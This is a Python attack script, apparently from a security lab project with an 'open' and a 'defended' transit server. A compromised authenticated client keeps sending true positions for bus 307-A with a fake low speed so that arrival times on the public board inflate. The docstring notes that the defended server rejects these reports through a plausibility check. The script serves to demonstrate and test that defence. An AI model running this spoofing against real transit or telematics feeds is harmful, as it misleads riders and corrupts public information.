#!/usr/bin/env python3
"""Advanced attack - ETA-average poisoning (compromised authenticated client).

The bus really keeps moving at a normal ~22 km/h, but the compromised device
*reports* a crawling speed (e.g. 2 km/h) on every update. The ETA engine averages
the reported speed, so arrival times balloon toward "never arriving" even though
the bus is on time -- a subtle denial-of-trust against riders.

  * Against the open server: reported speed is trusted, ETAs inflate.
  * Against the defended server: the plausibility check compares the reported speed
    with the speed implied by the position change since the last report; the gross
    mismatch is rejected (HTTP 422).

    python attacks/eta_poison.py --steps 8 --fake-speed 2
"""

from __future__ import annotations

import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from _client import AttackClient, base_arg_parser, summarize_board  # noqa: E402

from cybertransit.geo import point_at_distance  # noqa: E402
from cybertransit.state import RouteModel  # noqa: E402

TARGET_BUS = "307-A"
REAL_SPEED_KMH = 22.0


def run(server: str | None, steps: int, fake_speed: float, dt: float) -> None:
    route = RouteModel.from_file()
    poly = route.polyline
    atk = AttackClient(server, authenticated=True)

    # Put the bus ~700 m before a mid-route stop so it is that stop's serving bus;
    # the stop's ETA is then driven by this bus's (lied-about) speed.
    target = route.stops[3]
    offset = max(0.0, target.offset_m - 700.0)
    step_m = REAL_SPEED_KMH / 3.6 * dt  # bus genuinely advances this far per step

    print(f"[*] poisoning {TARGET_BUS}: moving at real ~{REAL_SPEED_KMH} km/h "
          f"but reporting {fake_speed} km/h")
    print(f"[*] target stop: {target.sequence} {target.name_en}\n")

    accepted = 0
    try:
        for i in range(1, steps + 1):
            offset += step_m
            lat, lon = point_at_distance(poly, offset)
            r = atk.send(
                {
                    "bus_id": TARGET_BUS,
                    "lat": round(lat, 6),
                    "lon": round(lon, 6),
                    "speed_kmh": fake_speed,   # the lie
                    "status": "in_service",
                    "timestamp": None,
                }
            )
            accepted += 1 if r.status_code < 400 else 0
            print(f"    step {i:>2} -> HTTP {r.status_code}  (reported {fake_speed} km/h)")
            time.sleep(dt)

        time.sleep(0.3)
        remaining_m = max(0.0, target.offset_m - offset)
        honest_eta = remaining_m / 1000.0 / REAL_SPEED_KMH * 60.0
        board = atk.board()
        row = next((s for s in board["stops"] if s["sequence"] == target.sequence), None)
        shown = row["eta_minutes"] if row else None
        serving = row["serving_bus"] if row else None
        print(f"\n[*] accepted {accepted}/{steps} poisoned reports")
        print(f"[*] stop '{target.name_en}' is ~{remaining_m:.0f} m away "
              f"(honest ETA ~{honest_eta:.1f} min)")
        print(f"[*] board now shows ETA = {shown} min  (serving bus {serving})")
        if shown is not None and honest_eta > 0 and shown > honest_eta * 2:
            print("    -> ETA poisoned: board badly overstates arrival time.")
        print("\n[*] board:")
        print(summarize_board(board))
    finally:
        atk.close()


def main() -> None:
    p = base_arg_parser(__doc__ or "ETA poisoning")
    p.add_argument("--steps", type=int, default=12)
    p.add_argument("--fake-speed", type=float, default=2.0, dest="fake_speed")
    p.add_argument("--dt", type=float, default=1.0)
    args = p.parse_args()
    run(args.server, args.steps, args.fake_speed, args.dt)


if __name__ == "__main__":
    main()
